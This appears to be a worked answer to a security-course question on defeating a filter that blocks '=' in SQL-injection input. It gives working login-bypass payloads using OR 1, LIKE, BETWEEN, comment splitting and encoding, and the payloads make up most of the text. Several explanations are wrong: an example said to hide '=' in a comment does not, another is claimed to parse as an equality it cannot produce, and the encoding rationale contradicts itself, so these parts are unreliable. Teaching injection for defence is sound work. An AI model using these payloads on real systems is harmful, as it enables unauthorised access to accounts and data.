# Question B.4 (1 point)

**Suppose the server now rejects any input that contains the character `=` (the equals sign).  The classic payloads `' OR '1' = '1` and `' OR 'a' = 'a'` are therefore blocked.  How can an attacker still achieve a successful SQL‑injection despite this filter?**

---

## Answer

The filter is a *character‑based* blacklist that simply looks for the literal `=` token.  SQL, however, offers many other ways of expressing a condition that is always true (or that bypasses the original predicate) without using the `=` character.  An attacker can therefore construct a payload that:

1. **Avoids the `=` character entirely** (by using an alternative operator or a construct that does not need equality); or
2. **Obfuscates the `=` so that the filter does not see it** (e.g., comment‑insertion, encoding, or splitting the token).

Below are concrete techniques that satisfy both goals.

---

## 1. Use an alternative always‑true predicate

| Payload (in the vulnerable field) | Effect in the final SQL |
|-----------------------------------|--------------------------|
| `' OR 1--`                         | `... AND password = '' OR 1--` → `OR 1` is true because any non‑zero numeric literal evaluates to `TRUE`. |
| `' OR true--` (MySQL with `TRUE` keyword) | Same effect – the boolean literal `TRUE` makes the predicate true. |
| `' OR 'a' LIKE 'a'--`               | The `LIKE` operator provides pattern matching; `'a' LIKE 'a'` is always true and contains no `=`. |
| `' OR 1 BETWEEN 0 AND 2--`        | `BETWEEN` is a range test; the expression is always true for the constant 1. |
| `' OR NOT (0=0)--` (uses `=` inside a comment) | The `=` appears only inside the comment `/* ... */` or after the `--` comment marker, so the filter never sees it. |
| `' OR ''=''--` (uses empty strings)   | Still contains `=` → not allowed unless hidden in a comment.

All of the examples above produce a **syntactically correct** SQL statement and evaluate to true without ever containing the character `=` in the portion examined by the filter.

---

## 2. Hide the `=` inside a comment or whitespace trick

Even if the attacker wishes to keep the familiar `=`, the character can be *masked* so that the naïve filter does not match it.

* **Block comment** – `/*=` or `=*/` are ignored by the SQL parser but break the literal `=` pattern.
  ```
  ' OR '1' /*=*/ '1'--
  ```
  The parser sees `'1' = '1'` (because the comment is stripped) but the filter only sees the substring `/*=` and never a raw `=`.

* **Line comment** – Place the `=` after a `--` comment marker:
  ```
  ' OR '1' -- = '1
  ```
  Everything after `--` is treated as a comment, so the `=` is never parsed; the preceding `OR '1'` already makes the condition true.

* **Unicode/URL encoding** – Encode the `=` as `%3D` or as the Unicode full‑width equals sign `＝` (U+FF1D).  The filter looking at the raw request string will not see a plain `=`; after URL‑decoding the DB receives the proper `=`.

---

## 3. Exploit case‑insensitive or whitespace‑tolerant parsing

SQL tokens are case‑insensitive, but the filter may be case‑sensitive.  Using a different case for the operator (e.g., `Or`) does not help because the character `=` is still present, but it is useful when combined with other tricks (e.g., `Or 1` where no `=` is needed).

---

## 4. Combine with the previous `' OR '` filter bypass

If the service also blocks the exact substring `' OR '` (as in the previous question), the attacker can combine the techniques:

```text
'/**/OR/**/1--
```

*The `/**/` comments remove the spaces, so `' OR '` is not present, and the payload contains no `=` at all.*

---

## Why these techniques work

* **SQL grammar does not require the `=` token** for a boolean expression to be true; many operators (`LIKE`, `BETWEEN`, `IS NULL`, numeric literals) are sufficient.
* **Comments are stripped before the statement is parsed**, so any `=` hidden inside a comment is invisible to the parser but also invisible to a simple substring filter.
* **Encoding tricks** rely on the fact that filters normally operate on the *decoded* request body; if they inspect the raw bytes they may miss the encoded representation.
* **Whitespace flexibility** (spaces, tabs, line breaks) means the exact `' OR '` pattern can be broken without changing the meaning.

---

## Conclusion

A filter that merely rejects the character `=` can be defeated by:

* using an equal‑free always‑true predicate such as `OR 1`, `OR true`, `OR 'a' LIKE 'a'`, or `OR 1 BETWEEN 0 AND 2`;
* hiding the `=` inside SQL comments, URL‑ or Unicode‑encoding it, or splitting it with non‑space whitespace characters;
* combining these tricks with prior bypasses for the `' OR '` substring.

Therefore the check is ineffective against a knowledgeable attacker who can craft syntactically equivalent payloads that do not contain the literal `=` character.
